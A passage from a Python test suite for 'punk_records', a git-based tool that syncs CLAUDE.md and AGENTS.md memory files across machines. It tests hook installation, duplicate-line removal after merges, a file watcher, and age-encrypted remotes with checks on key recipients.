        code, _, err = self.cli("hook", "session-end", stdin=json.dumps({"cwd": str(p)}))
        self.assertEqual(code, 2)
        self.assertIn("hook session-end failed", err)

    def test_warns_when_hook_python_cannot_import_punk(self):
        from unittest import mock

        from punk_records import hooks
        with mock.patch.object(hooks, "runnable", return_value=False):
            code, _, err = self.cli("install-hooks")
        self.assertEqual(code, 0)
        self.assertIn("cannot import punk_records without PYTHONPATH", err)
        self.cli("install-hooks", "--uninstall")
        with mock.patch.object(hooks, "runnable", return_value=True):
            self.assertEqual(self.cli("install-hooks")[2], "")

    def test_installed_command_runs_as_written(self):
        """Run the exact exec-form command from settings.json, like Claude Code does (no shell)."""
        p = self.project("app")
        (p / "CLAUDE.md").write_text("v1\n")
        sid = self.store.track(p)
        self.store.save()
        (self.store.records / sid / "CLAUDE.md").write_text("v2\n")
        self.store.commit("other machine")
        self.cli("install-hooks")
        h = json.loads(self.settings.read_text())["hooks"]["SessionStart"][-1]["hooks"][0]
        r = subprocess.run([h["command"], *h["args"]], input=json.dumps({"cwd": str(p)}).encode(),
                           capture_output=True, env={**os.environ, "PYTHONPATH": str(ROOT / "src")})
        self.assertEqual((r.returncode, r.stdout), (0, b""), r.stderr)
        self.assertEqual((p / "CLAUDE.md").read_text(), "v2\n")


class TestDedupe(Base):
    def setUp(self):
        super().setUp()
        self.store = Store(self.tmp / "s")
        self.store.init(track_global=False)
        self.p = self.project("app")
        (self.p / "CLAUDE.md").write_text("x\n")
        self.sid = self.store.track(self.p)
        self.store.save()

    def record(self, data: bytes, rel="CLAUDE.md"):
        (self.store.records / self.sid / rel).write_bytes(data)
        self.store.commit("union merge")
        self.store.restore()

    def cli(self, *args):
        from contextlib import redirect_stderr, redirect_stdout
        from io import StringIO
        out, err = StringIO(), StringIO()
        with redirect_stdout(out), redirect_stderr(err):
            code = cli.main(["--home", str(self.store.root), *args])
        return code, out.getvalue(), err.getvalue()

    def test_dedupe_lines_rules(self):
        from punk_records.dedupe import dedupe_lines
        text = ("# rules\n- docker needed\n\n## Notes\n- ci is slow\n- docker needed\n\n"
                "```python\nx = 1\nx = 1\n```\n```python\nx = 1\n```\n"
                "## Notes\n---\n---\n| a |\n|---|\n|---|\n  - nested\n  - nested\n- nested\n"
                "- trailing  \n- trailing\n")
        out, removed = dedupe_lines(text.encode())
        self.assertEqual([n for n, _ in removed], [6, 22, 25])
        self.assertEqual([t for _, t in removed], ["- docker needed", "  - nested", "- trailing"])
        self.assertEqual(out.decode(), text.replace("- ci is slow\n- docker needed\n", "- ci is slow\n")
                         .replace("  - nested\n  - nested\n", "  - nested\n")
                         .replace("- trailing  \n- trailing\n", "- trailing  \n"))

    def test_code_blocks_are_never_touched(self):
        from punk_records.dedupe import dedupe_lines
        cases = {
            # a ~~~ block showing a ``` fence: the inner line must not close it
            b"~~~\n```\nx = 1\nx = 1\n```\n~~~\n- a\n- a\n": [(8, "- a")],
            # a longer fence is closed only by an equal or longer fence of the same kind
            b"````\n```\nfoo\nfoo\n```\n````\n- b\n- b\n": [(8, "- b")],
            # a fence line with text after it does not close the block
            b"```\n``` not a close\ny\ny\n```\n- c\n- c\n": [(7, "- c")],
            # indented (4 spaces or tab) code
            b"Example:\n\n    make test\n    make test\n\tgo\n\tgo\n- d\n- d\n": [(8, "- d")],
        }
        for data, expected in cases.items():
            self.assertEqual(dedupe_lines(data)[1], expected, data)

    def test_line_endings_and_final_newline_kept(self):
        from punk_records.dedupe import dedupe_lines
        self.assertEqual(dedupe_lines(b"a\r\nb\r\na\r\n")[0], b"a\r\nb\r\n")
        self.assertEqual(dedupe_lines(b"a\nb\na")[0], b"a\nb\n")
        self.assertEqual(dedupe_lines(b"a\nb\n"), (b"a\nb\n", []))

    def test_dry_run_by_default(self):
        self.record(b"- a\n- b\n- a\n")
        before = self.store.git("rev-parse", "HEAD").stdout
        code, out, _ = self.cli("dedupe")
        self.assertEqual(code, 1)  # like `punk diff`: duplicates found
        self.assertIn(f"{self.sid}/CLAUDE.md:3: - a", out)
        self.assertIn("--apply", out)
        self.assertEqual((self.store.records / self.sid / "CLAUDE.md").read_bytes(), b"- a\n- b\n- a\n")
        self.assertEqual(self.store.git("rev-parse", "HEAD").stdout, before)

    def test_apply_commits_and_restores(self):
        self.record(b"- a\n- b\n- a\n")
        code, out, _ = self.cli("dedupe", "--apply")
        self.assertEqual(code, 0, out)
        self.assertEqual((self.store.records / self.sid / "CLAUDE.md").read_bytes(), b"- a\n- b\n")
        self.assertEqual((self.p / "CLAUDE.md").read_bytes(), b"- a\n- b\n")
        self.assertIn("dedupe", self.store.git("log", "-1", "--format=%s").stdout)
        self.assertEqual(self.cli("dedupe"), (0, "no duplicate lines\n", ""))
        self.assertEqual(self.store.save(), [])

    def test_apply_never_clobbers_local_edits(self):
        self.record(b"- a\n- b\n- a\n")
        (self.p / "CLAUDE.md").write_bytes(b"- a\n- b\n- a\n- local edit\n")
        code, out, err = self.cli("dedupe", "--apply")
        self.assertEqual(code, 1)
        self.assertIn("conflict", out)
        self.assertEqual((self.p / "CLAUDE.md").read_bytes(), b"- a\n- b\n- a\n- local edit\n")

    def test_filters(self):
        self.record(b"- a\n- a\n")
        (self.store.records / self.sid / "AGENTS.md").write_bytes(b"- z\n- z\n")
        self.store.commit("more")
        _, out, _ = self.cli("dedupe", self.sid, "AGENTS.md")
        self.assertIn("AGENTS.md:2: - z", out)
        self.assertNotIn("CLAUDE.md", out)
        self.assertEqual(self.cli("dedupe", "github.com/nope/nope")[0], 2)
        self.assertEqual(self.cli("dedupe", self.sid, "napkin.md")[0], 2)

    def test_non_utf8_files_are_left_alone(self):
        (self.store.records / self.sid / "napkin.md").write_bytes(b"caf\xe9\ncaf\xe9\n")
        self.store.commit("latin-1 file")
        self.assertEqual(self.cli("dedupe")[1], "no duplicate lines\n")
        self.assertEqual((self.store.records / self.sid / "napkin.md").read_bytes(), b"caf\xe9\ncaf\xe9\n")

    def test_real_union_merge_duplicate(self):
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        git("remote", "add", "origin", str(remote), cwd=self.store.root)
        (self.p / "CLAUDE.md").write_text("# rules\n- tabs\n\n## Notes\n- ci is slow\n")
        self.store.sync()
        b = Store(self.tmp / "b-store")
        b.init(str(remote), machine="b", track_global=False)
        pb = self.project("b/app")
        b.track(pb)
        b.sync()
        (self.p / "CLAUDE.md").write_text("# rules\n- tabs\n- docker needed\n\n## Notes\n- ci is slow\n")
        (pb / "CLAUDE.md").write_text("# rules\n- tabs\n\n## Notes\n- ci is slow\n- docker needed\n")
        self.store.sync()
        b.sync()
        self.store.sync()
        self.assertEqual((self.p / "CLAUDE.md").read_text().count("- docker needed"), 2)
        self.cli("dedupe", "--apply")
        self.assertEqual((self.p / "CLAUDE.md").read_text(),
                         "# rules\n- tabs\n- docker needed\n\n## Notes\n- ci is slow\n")


class TestWatch(Base):
    def setUp(self):
        super().setUp()
        self.store = Store(self.tmp / "s")
        self.store.init(track_global=False)
        self.p = self.project("app")
        (self.p / "CLAUDE.md").write_text("v1\n")
        self.sid = self.store.track(self.p)
        self.store.save()
        self.lines = []

    def watcher(self, **kw):
        from punk_records.watch import Watcher
        return Watcher(self.store, out=self.lines.append, **kw)

    def record(self):
        return (self.store.records / self.sid / "CLAUDE.md").read_text()

    def edit(self, text, bump):
        f = self.p / "CLAUDE.md"
        f.write_text(text)
        st = f.stat()
        os.utime(f, ns=(st.st_atime_ns, st.st_mtime_ns + bump))  # make the change visible to mtime polling

    def test_saves_after_changes_settle(self):
        w = self.watcher(debounce=2)
        w.tick(0)
        self.edit("v2\n", 1_000_000_000)
        w.tick(1)  # change seen, waiting for it to settle
        self.assertEqual(self.record(), "v1\n")
        self.edit("v3\n", 2_000_000_000)
        w.tick(2.5)  # still changing: the timer restarts
        self.assertEqual(self.record(), "v1\n")
        w.tick(4)  # 1.5 s quiet: not yet
        self.assertEqual(self.record(), "v1\n")
        w.tick(4.6)  # 2.1 s quiet: save once
        self.assertEqual(self.record(), "v3\n")
        self.assertTrue(any("update" in x and "CLAUDE.md" in x for x in self.lines), self.lines)
        commits = self.store.git("rev-list", "--count", "HEAD").stdout.strip()
        w.tick(10)
        self.assertEqual(self.store.git("rev-list", "--count", "HEAD").stdout.strip(), commits)

    def test_start_saves_edits_made_while_not_watching(self):
        self.edit("offline edit\n", 1_000_000_000)
        self.watcher().start()
        self.assertEqual(self.record(), "offline edit\n")

    def test_new_files_are_noticed_at_the_next_rescan(self):
        from unittest import mock
        w = self.watcher(debounce=0, rescan=10)
        w.tick(0)
        (self.p / "napkin.md").write_text("new\n")
        with mock.patch("punk_records.watch.scan", side_effect=AssertionError("walked the tree")):
            w.tick(1)  # between rescans: only known files are checked, no directory walk
            w.tick(2)
        self.assertFalse((self.store.records / self.sid / "napkin.md").exists())
        w.tick(10)  # full rescan finds it
        w.tick(11)
        self.assertEqual((self.store.records / self.sid / "napkin.md").read_text(), "new\n")

    def test_known_files_are_checked_every_look(self):
        w = self.watcher(debounce=0, rescan=1000)
        w.tick(0)
        self.edit("v2\n", 1_000_000_000)
        w.tick(1)
        w.tick(2)
        self.assertEqual(self.record(), "v2\n")
        (self.p / "CLAUDE.md").unlink()  # a deleted file is a change too
        w.tick(3)
        w.tick(4)
        self.assertFalse((self.store.records / self.sid / "CLAUDE.md").exists())

    @unittest.skipUnless(can_symlink(), "symlinks not supported here")
    def test_edits_through_followed_dotfile_links_are_seen(self):
        home = Path(os.environ["HOME"])
        (home / "dotfiles").mkdir()
        (home / "dotfiles" / "CLAUDE.md").write_text("prefs\n")
        (home / ".claude").mkdir()
        os.symlink(os.path.join("..", "dotfiles", "CLAUDE.md"), home / ".claude" / "CLAUDE.md")
        self.store.track(home, sid="global", kind="global")
        w = self.watcher(debounce=0, rescan=1000)
        w.tick(0)
        f = home / "dotfiles" / "CLAUDE.md"
        f.write_text("prefs\nmore\n")
        st = f.stat()
        os.utime(f, ns=(st.st_atime_ns, st.st_mtime_ns + 1_000_000_000))
        w.tick(1)
        w.tick(2)
        self.assertEqual((self.store.records / "global" / ".claude" / "CLAUDE.md").read_text(), "prefs\nmore\n")

    def test_sync_every(self):
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        git("remote", "add", "origin", str(remote), cwd=self.store.root)
        w = self.watcher(sync_every=60)
        w.tick(0)
        w.tick(30)
        self.assertNotEqual(subprocess.run(["git", "--git-dir", str(remote), "rev-parse", "main"],
                                           capture_output=True).returncode, 0)  # nothing pushed yet
        w.tick(61)
        pushed = subprocess.run(["git", "--git-dir", str(remote), "show", f"main:records/{self.sid}/CLAUDE.md"],
                                capture_output=True, text=True).stdout
        self.assertEqual(pushed, "v1\n")

    def test_errors_are_reported_and_watching_continues(self):
        from unittest import mock
        w = self.watcher(debounce=0)
        w.tick(0)
        self.edit("v2\n", 1_000_000_000)
        with mock.patch.object(self.store, "save", side_effect=PunkError("git add -A failed: index.lock")):
            w.tick(1)
            w.tick(2)
        self.assertTrue(any("index.lock" in x for x in self.lines), self.lines)
        w.tick(3)  # the change is still pending: retried
        self.assertEqual(self.record(), "v2\n")

    def test_only_given_satellites_and_missing_roots(self):
        other = self.project("other", remote="git@github.com:me/other.git")
        (other / "CLAUDE.md").write_text("o1\n")
        osid = self.store.track(other)
        self.store.save()
        w = self.watcher(ids=[self.sid], debounce=0)
        w.tick(0)
        (other / "CLAUDE.md").write_text("o2\n")
        self.edit("v2\n", 1_000_000_000)
        w.tick(1)
        w.tick(2)
        self.assertEqual(self.record(), "v2\n")
        self.assertEqual((self.store.records / osid / "CLAUDE.md").read_text(), "o1\n")
        import shutil
        shutil.rmtree(self.p)  # a tracked project that is gone must not stop the watcher
        w.tick(3)
        w.tick(4)

    def test_cli_rejects_bad_timings_and_ids(self):
        from contextlib import redirect_stderr, redirect_stdout
        from io import StringIO
        from unittest import mock
        # if validation were missing, the watcher would start: stop it at the first sleep instead of hanging
        with mock.patch("punk_records.watch.time.sleep", side_effect=KeyboardInterrupt), \
                redirect_stdout(StringIO()), redirect_stderr(StringIO()):
            for args in (["--interval", "0"], ["--debounce", "-1"]):
                with self.assertRaises(SystemExit) as e:
                    cli.main(["--home", str(self.store.root), "watch", *args])
                self.assertEqual(e.exception.code, 2)
            self.assertEqual(cli.main(["--home", str(self.store.root), "watch", "github.com/nope/nope"]), 2)

    def test_cli_runs_until_interrupted(self):
        from contextlib import redirect_stdout
        from io import StringIO
        from unittest import mock
        self.edit("offline edit\n", 1_000_000_000)
        out = StringIO()
        with mock.patch("punk_records.watch.time.sleep", side_effect=KeyboardInterrupt), redirect_stdout(out):
            code = cli.main(["--home", str(self.store.root), "watch", "--interval", "1"])
        self.assertEqual(code, 0)
        self.assertIn("watching 1 satellite", out.getvalue())
        self.assertIn("stopped", out.getvalue())
        self.assertEqual(self.record(), "offline edit\n")


def have_age():
    import shutil
    return bool(shutil.which("age") and shutil.which("age-keygen"))


@unittest.skipUnless(have_age(), "age is not installed")
class TestEncryption(Base):
    def setUp(self):
        super().setUp()
        self.remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(self.remote), cwd=self.tmp)
        self.key_a = self.tmp / "keys" / "a.key"
        os.environ["PUNK_AGE_KEY"] = str(self.key_a)

    def machine(self, name, key=None, join=False):
        if key:
            os.environ["PUNK_AGE_KEY"] = str(key)
        s = Store(self.tmp / f"{name}-store")
        if join:
            s.init(machine=name, track_global=False, encrypted=str(self.remote))
        else:
            s.init(machine=name, track_global=False)
        p = self.project(f"{name}/app")
        return s, p

    def crypt(self, store):
        from punk_records.crypt import Crypt
        return Crypt(store)

    def remote_files(self):
        r = subprocess.run(["git", "--git-dir", str(self.remote), "ls-tree", "-r", "--name-only", "main"],
                           capture_output=True, text=True)
        return r.stdout.split()

    def test_git_maintenance_never_runs_behind_a_sync(self):
        """#74: git starts `maintenance run --auto --detach` after a fetch or commit; its `repack -d`
        deletes loose objects and their folders, and is thought to have overlapped punk's rebase onto
        the remote ("unable to create temporary file"). Now punk's commands never start it, and sync
        runs it once, in the foreground, after the push."""
        trace = self.tmp / "trace"
        trace.mkdir()
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("base\n")
        a.track(pa)
        self.crypt(a).setup(str(self.remote))
        a.sync()
        b, pb = self.machine("b", join=True)
        b.track(pb)
        b.sync()
        (pa / "CLAUDE.md").write_text("base\n- from A\n")
        (pb / "CLAUDE.md").write_text("base\n- from B\n")
        a.sync()
        with unittest.mock.patch.dict(os.environ, {"GIT_TRACE2_EVENT": str(trace)}):
            b.sync()  # fetches, rebases onto A's change, pushes
        started = {}
        for f in trace.iterdir():
            for line in f.read_text(errors="replace").splitlines():
                event = json.loads(line)
                if event.get("event") == "start":
                    started[event["sid"]] = (event["time"], event["argv"])
        # the remote's own maintenance (under receive-pack) runs in the remote, not in the store
        ours = sorted(v for sid, v in started.items()
                      if not any("receive-pack" in x for x in started.get(sid.rpartition("/")[0], ("", ""))[1]))
        def first(word):
            return next(t for t, argv in ours if word in argv)
        maintenance = [(t, argv) for t, argv in ours if "maintenance" in argv or ("gc" in argv and "--auto" in argv)]
        self.assertTrue(maintenance, "no maintenance run seen")
        self.assertEqual([argv for _, argv in maintenance if "--detach" in argv], [])
        self.assertTrue(all("--auto" in argv for _, argv in maintenance), maintenance)  # only when due
        self.assertTrue(all(t > first("push") > first("rebase") for t, _ in maintenance), maintenance)
        self.assertIn("- from A", (pb / "CLAUDE.md").read_text())

    def test_the_session_end_hook_maintains_the_store_after_its_push(self):
        """#74, review round 2: the hooks call save and exchange, not sync; with git's automatic
        maintenance off, the end hook must run it itself, after the push, even when the push fails."""
        from punk_records import hooks
        trace = self.tmp / "trace"
        trace.mkdir()
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("base\n")
        a.track(pa)
        self.crypt(a).setup(str(self.remote))
        with unittest.mock.patch.dict(os.environ, {"GIT_TRACE2_EVENT": str(trace)}):
            (pa / "CLAUDE.md").write_text("base\n- more\n")
            hooks.session(a, "end", pa)
        by_sid = {e["sid"]: (e["time"], e["argv"]) for f in trace.iterdir()
                  for e in map(json.loads, f.read_text(errors="replace").splitlines())
                  if e.get("event") == "start"}
        # the remote's own maintenance (under receive-pack) runs in the remote, not in the store
        started = sorted(v for sid, v in by_sid.items()
                         if not any("receive-pack" in x for x in by_sid.get(sid.rpartition("/")[0], ("", ()))[1]))
        push = next(t for t, argv in started if "push" in argv)
        runs = [(t, argv) for t, argv in started if "maintenance" in argv]
        self.assertEqual(len(runs), 2, runs)  # the store, and the encrypted transport repository
        self.assertTrue(all(t > push and "--auto" in argv and "--detach" not in argv for t, argv in runs), runs)
        # the push fails (no remote any more): the store is still maintained
        self.remote.rename(self.tmp / "remote-gone")  # git's objects are read-only: no rmtree on Windows
        (pa / "CLAUDE.md").write_text("base\n- more\n- again\n")
        with unittest.mock.patch.object(Store, "_maintain") as maintain:
            out = hooks.session(a, "end", pa)
        self.assertTrue(any("could not sync" in n for n in out.notes), out.notes)
        maintain.assert_called_once_with(wait=False)
        with unittest.mock.patch.object(Store, "_maintain") as maintain:
            with self.assertRaises(PunkError):
                a.sync()
        maintain.assert_called_once_with()  # a sync that fails is maintained too

    @unittest.skipIf(os.name == "nt", "the lock holder below uses fcntl")
    def test_the_session_end_hook_skips_maintenance_when_the_store_is_busy(self):
        """#74, review round 3: another punk process taking the store right after the push must not
        make the hook wait for the lock or report a pushed session end as failed."""
        from punk_records import hooks
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("base\n")
        a.track(pa)
        self.crypt(a).setup(str(self.remote))
        holder = []
        real_exchange = Store.exchange

        def exchange(store, *args, **kwargs):
            result = real_exchange(store, *args, **kwargs)
            ready = self.tmp / "held"
            holder.append(subprocess.Popen([sys.executable, "-c", (
                "import fcntl, os, sys, time\n"
                f"fd = os.open({str(store.root / '.git' / 'punk.lock')!r}, os.O_RDWR | os.O_CREAT)\n"
                "fcntl.flock(fd, fcntl.LOCK_EX)\n"
                f"open({str(ready)!r}, 'w').close()\n"
                "time.sleep(30)\n")]))
            deadline = time.monotonic() + 15
            while not ready.exists():
                if holder[-1].poll() is not None or time.monotonic() > deadline:
                    raise AssertionError("the lock holder did not start")
                time.sleep(0.05)
            return result

        (pa / "CLAUDE.md").write_text("base\n- more\n")
        git_calls = []
        real_git = Store.git

        def git(store, *args, **kwargs):
            git_calls.append(args)
            return real_git(store, *args, **kwargs)

        try:
            with unittest.mock.patch.object(Store, "exchange", exchange), \
                    unittest.mock.patch.object(Store, "git", git), \
                    unittest.mock.patch.dict(os.environ, {"PUNK_LOCK_TIMEOUT": "20"}):
                started = time.monotonic()
                out = hooks.session(a, "end", pa)
                took = time.monotonic() - started
        finally:
            for p in holder:
                p.kill()
                p.wait()
        self.assertFalse(out.failed, out.notes)
        self.assertEqual([n for n in out.notes if "failed" in n or "another punk" in n], [])
        self.assertLess(took, 10)
        self.assertNotIn("maintenance", [x for call in git_calls for x in call])

    def test_a_relative_home_works_with_an_encrypted_remote(self):
        """#61: `punk --home <relative> sync` doubled the store path in git commands (sE/sE/.git/...)."""
        cwd = os.getcwd()
        os.chdir(self.tmp)
        try:
            self.assertEqual(cli.main(["--home", "rel-store", "init", "--no-global", "--machine", "r"]), 0)
            self.assertEqual(cli.main(["--home", "rel-store", "encrypt", "init", str(self.remote)]), 0)
            self.assertEqual(cli.main(["--home", "rel-store", "sync"]), 0)
            self.assertEqual(self.remote_files(), ["punk-records.bundle.age", "punk-records.recipients"])
            with unittest.mock.patch.dict(os.environ, {"PUNK_HOME": "rel-store"}):  # the same through PUNK_HOME
                self.assertEqual(cli.main(["sync"]), 0)
                self.assertTrue(Store().root.is_absolute())  # and for callers that pass no home at all
            if os.name != "nt":  # `..` after a symlink is left to the OS, as before: not collapsed as text
                (self.tmp / "elsewhere" / "deep").mkdir(parents=True)
                (self.tmp / "link").symlink_to(self.tmp / "elsewhere" / "deep", target_is_directory=True)
                self.assertEqual(Store("link/../st").root.resolve(), (self.tmp / "elsewhere" / "st").resolve())
        finally:
            os.chdir(cwd)

    def test_two_machines_share_an_encrypted_remote(self):
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("# rules\n- secret sauce: use tabs\n")
        sid = a.track(pa)
        self.crypt(a).setup(str(self.remote))
        self.assertTrue(self.key_a.is_file())
        if os.name != "nt":
            self.assertEqual(self.key_a.stat().st_mode & 0o777, 0o600)
        a.sync()
        self.assertEqual(self.remote_files(), ["punk-records.bundle.age", "punk-records.recipients"])
        keys = subprocess.run(["git", "--git-dir", str(self.remote), "cat-file", "blob",
                               "main:punk-records.recipients"], capture_output=True, text=True).stdout
        self.assertEqual(keys.split(), [self.crypt(a).public_key()])
        blob = subprocess.run(["git", "--git-dir", str(self.remote), "cat-file", "blob",
                               "main:punk-records.bundle.age"], capture_output=True).stdout
        self.assertTrue(blob.startswith(b"age-encryption.org/v1"))
        self.assertNotIn(b"secret sauce", blob)
        self.assertNotIn(b"CLAUDE.md", blob)

        b, pb = self.machine("b", join=True)  # same key file, as if copied
        b.track(pb)
        b.sync()
        self.assertEqual((pb / "CLAUDE.md").read_text(), "# rules\n- secret sauce: use tabs\n")

        # concurrent appends still union-merge (merges happen locally, in plain text)
        (pa / "CLAUDE.md").write_text((pa / "CLAUDE.md").read_text() + "- from A\n")
        (pb / "CLAUDE.md").write_text((pb / "CLAUDE.md").read_text() + "- from B\n")
        a.sync()
        b.sync()
        a.sync()
        for p in (pa, pb):
            self.assertIn("- from A", (p / "CLAUDE.md").read_text())
            self.assertIn("- from B", (p / "CLAUDE.md").read_text())
        count = subprocess.run(["git", "--git-dir", str(self.remote), "rev-list", "--count", "main"],
                               capture_output=True, text=True).stdout.strip()
        self.assertEqual(count, "1")  # one encrypted file, replaced on every push; history is inside it
        self.assertIn(sid, [x for _, x in [(0, s) for s in b.satellites()]])

    def test_lease_protects_a_concurrent_push(self):
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("base\n")
        a.track(pa)
        self.crypt(a).setup(str(self.remote))
        a.sync()
        b, pb = self.machine("b", join=True)
        b.track(pb)
        b.sync()
        c = self.crypt(a)
        stale = c.remote_head()
        (pb / "CLAUDE.md").write_text("base\n- b\n")
        b.sync()
        a.save()
        self.assertFalse(c.push(expected=stale))  # remote moved since `stale`: refused, nothing lost
        a.sync()
        self.assertIn("- b", (pa / "CLAUDE.md").read_text())

    def test_a_refused_push_is_merged_and_retried(self):
        from unittest import mock

        from punk_records.crypt import Crypt
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("base\n")
        a.track(pa)
        self.crypt(a).setup(str(self.remote))
        a.sync()
        b, pb = self.machine("b", join=True)
        b.track(pb)
        b.sync()
        (pa / "CLAUDE.md").write_text("base\n- from A\n")
        (pb / "CLAUDE.md").write_text("base\n- from B\n")
        real_push, raced = Crypt.push, []

        def push(crypt, expected):
            if crypt.store.root == b.root and not raced:
                raced.append(True)
                a.sync()  # A pushes between B's merge and B's push
            return real_push(crypt, expected)

        with mock.patch.object(Crypt, "push", push):
            b.sync()
        self.assertEqual(raced, [True])
        a.sync()
        for p in (pa, pb):
            self.assertIn("- from A", (p / "CLAUDE.md").read_text())
            self.assertIn("- from B", (p / "CLAUDE.md").read_text())

    def test_plain_remote_is_refused_when_encrypted(self):
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("x\n")
        a.track(pa)
        self.crypt(a).setup(str(self.remote))
        plain = self.tmp / "plain.git"
        git("init", "-q", "--bare", str(plain), cwd=self.tmp)
        git("remote", "add", "origin", str(plain), cwd=a.root)
        with self.assertRaises(PunkError) as e:
            a.sync()
        self.assertIn("unencrypted", str(e.exception))
        self.assertNotEqual(subprocess.run(["git", "--git-dir", str(plain), "rev-parse", "main"],
                                           capture_output=True).returncode, 0)  # nothing was pushed in plain

    def test_setup_refuses_a_store_with_a_plain_remote(self):
        a, _ = self.machine("a")
        git("remote", "add", "origin", str(self.tmp / "plain.git"), cwd=a.root)
        with self.assertRaises(PunkError):
            self.crypt(a).setup(str(self.remote))

    def test_wrong_key_and_recipients(self):
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("x\n")
        a.track(pa)
        self.crypt(a).setup(str(self.remote))
        a.sync()
        key_b = self.tmp / "keys" / "b.key"
        os.environ["PUNK_AGE_KEY"] = str(key_b)
        with self.assertRaises(PunkError) as e:
            self.machine("b", join=True)
        self.assertIn("add-recipient", str(e.exception))
        b = Store(self.tmp / "b-store")
        pub_b = self.crypt(b).public_key()
        self.assertTrue(pub_b.startswith("age1"))
        os.environ["PUNK_AGE_KEY"] = str(self.key_a)
        with self.assertRaises(PunkError):
            self.crypt(a).add_recipient("age1notarealkey")
        self.crypt(a).add_recipient(pub_b)
        a.sync()  # now encrypted to A's and B's keys
        os.environ["PUNK_AGE_KEY"] = str(key_b)
        self.assertFalse(b.root.exists())  # the failed join cleaned up after itself
        b2, pb = self.machine("b", join=True)
        b2.track(pb)
        with self.assertRaises(NeedsAttention):  # b encrypts to its own key only: push held back
            b2.sync()
        self.assertEqual((pb / "CLAUDE.md").read_text(), "x\n")

    def test_a_machine_with_its_own_key_never_locks_the_others_out(self):
        """A machine that joined with its own key encrypted its first push to itself only, so every
        machine that could read the remote before could not any more. It now holds the push back
        (and still restores) until it encrypts to as many keys as the remote it pulled."""
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("from a\n")
        sid = a.track(pa)
        self.crypt(a).setup(str(self.remote))
        key_b = self.tmp / "keys" / "b.key"
        os.environ["PUNK_AGE_KEY"] = str(key_b)
        pub_b = self.crypt(Store(self.tmp / "b-store")).public_key()  # makes b's key
        os.environ["PUNK_AGE_KEY"] = str(self.key_a)
        pub_a = self.crypt(a).public_key()
        self.crypt(a).add_recipient(pub_b)
        a.sync()  # the remote is now encrypted to a's and b's keys
        head = subprocess.run(["git", "--git-dir", str(self.remote), "rev-parse", "main"],
                              capture_output=True, text=True).stdout

        b, pb = self.machine("b", key=key_b, join=True)
        b.track(pb)
        (pb / "AGENTS.md").write_text("from b\n")
        with self.assertRaises(NeedsAttention) as e:
            b.sync()
        self.assertIn("add-recipient", str(e.exception))
        self.assertIn(pub_a, str(e.exception))  # names the key a push would drop
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = cli.main(["--home", str(b.root), "sync"])
        self.assertEqual(code, 2)  # the command says so too, after showing what it restored
        self.assertEqual(out.getvalue().strip(), "restored")
        self.assertIn("punk: not pushed:", err.getvalue())
        self.assertEqual((pb / "CLAUDE.md").read_text(), "from a\n")  # restored all the same
        self.assertEqual(subprocess.run(["git", "--git-dir", str(self.remote), "rev-parse", "main"],
                                        capture_output=True, text=True).stdout, head)  # nothing pushed
        os.environ["PUNK_AGE_KEY"] = str(self.key_a)
        a.sync()  # a can still read the remote

        # Adding another key instead of a's makes the counts equal but still drops a: held back,
        # naming the key that is missing.
        os.environ["PUNK_AGE_KEY"] = str(self.tmp / "keys" / "c.key")
        pub_c = self.crypt(Store(self.tmp / "c-store")).public_key()
        os.environ["PUNK_AGE_KEY"] = str(key_b)
        self.crypt(b).add_recipient(pub_c)
        with self.assertRaises(NeedsAttention) as e:
            b.sync()
        self.assertIn(pub_a, str(e.exception))
        self.assertNotIn(pub_c, str(e.exception))
        self.crypt(b).add_recipient(pub_a)
        b.sync()  # encrypts to a's, b's and c's keys now
        os.environ["PUNK_AGE_KEY"] = str(self.key_a)
        with self.assertRaises(NeedsAttention) as e:  # a would drop c, which b added
            a.sync()
        self.assertIn(pub_c, str(e.exception))
        self.assertEqual((pa / "AGENTS.md").read_text(), "from b\n")  # restored all the same
        self.crypt(a).add_recipient(pub_c)
        a.sync()
        self.assertEqual(sid, b.satellite_for(pb))

    def test_a_bundle_without_a_key_list_falls_back_to_the_count(self):
        """Bundles pushed before the key list have only their stanza count to go by."""
        from punk_records.crypt import PushWithheld
        a, _ = self.machine("a")
        c = self.crypt(a)
        c.public_key()
        c.readers, c.remote_keys = 2, None
        with self.assertRaises(PushWithheld) as e:
            c._check_readers()
        self.assertIn("2 keys", str(e.exception))
        c.readers = 1
        c._check_readers()  # one key, this machine's: fine

    def test_readers_counts_only_x25519_stanzas(self):
        from punk_records.crypt import _readers
        head = b"age-encryption.org/v1\n"
        two = head + b"-> X25519 aaa\nbody\n-> X25519 bbb\nbody\n-> 7Z-grease x\nbody\n--- mac\n\x00-> X25519 ccc"
        self.assertEqual(_readers(two), 2)  # grease is not a reader; nothing after the header counts
        self.assertEqual(_readers(b"not an age file -> X25519 aaa\n"), 0)

    def test_a_store_started_separately_joins_an_encrypted_remote(self):
        """#64: the #51 join through an encrypted remote. A store with its own history that is pointed
        at an encrypted remote keeps what only it had, shows a differing memory as a conflict, never
        overwrites a local file, and keeps its old history under refs/punk/before-join/."""
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("- from a\n")
        (pa / "AGENTS.md").write_text("- agents from a\n")
        sid = a.track(pa)
        self.crypt(a).setup(str(self.remote))
        a.sync()
        c, pc = self.machine("c")  # its own `punk init`, same copied key
        (pc / "CLAUDE.md").write_text("- from c\n")
        other = self.project("c/other", remote="git@github.com:me/other.git")
        (other / "CLAUDE.md").write_text("- other from c\n")
        self.assertEqual(c.track(pc), sid)
        other_id = c.track(other)
        c.save()
        before = c.git("rev-parse", "HEAD").stdout.strip()
        a_head = a.git("rev-parse", "HEAD").stdout.strip()
        self.crypt(c).setup(str(self.remote))
        acts = c.sync()
        self.assertTrue(any("joined" in n for n in c.notices))
        joined = c.git("log", "-1", "--grep=^join", "--format=%P").stdout.split()
        self.assertEqual(joined, [a_head])  # one commit on top of the remote's history: linear
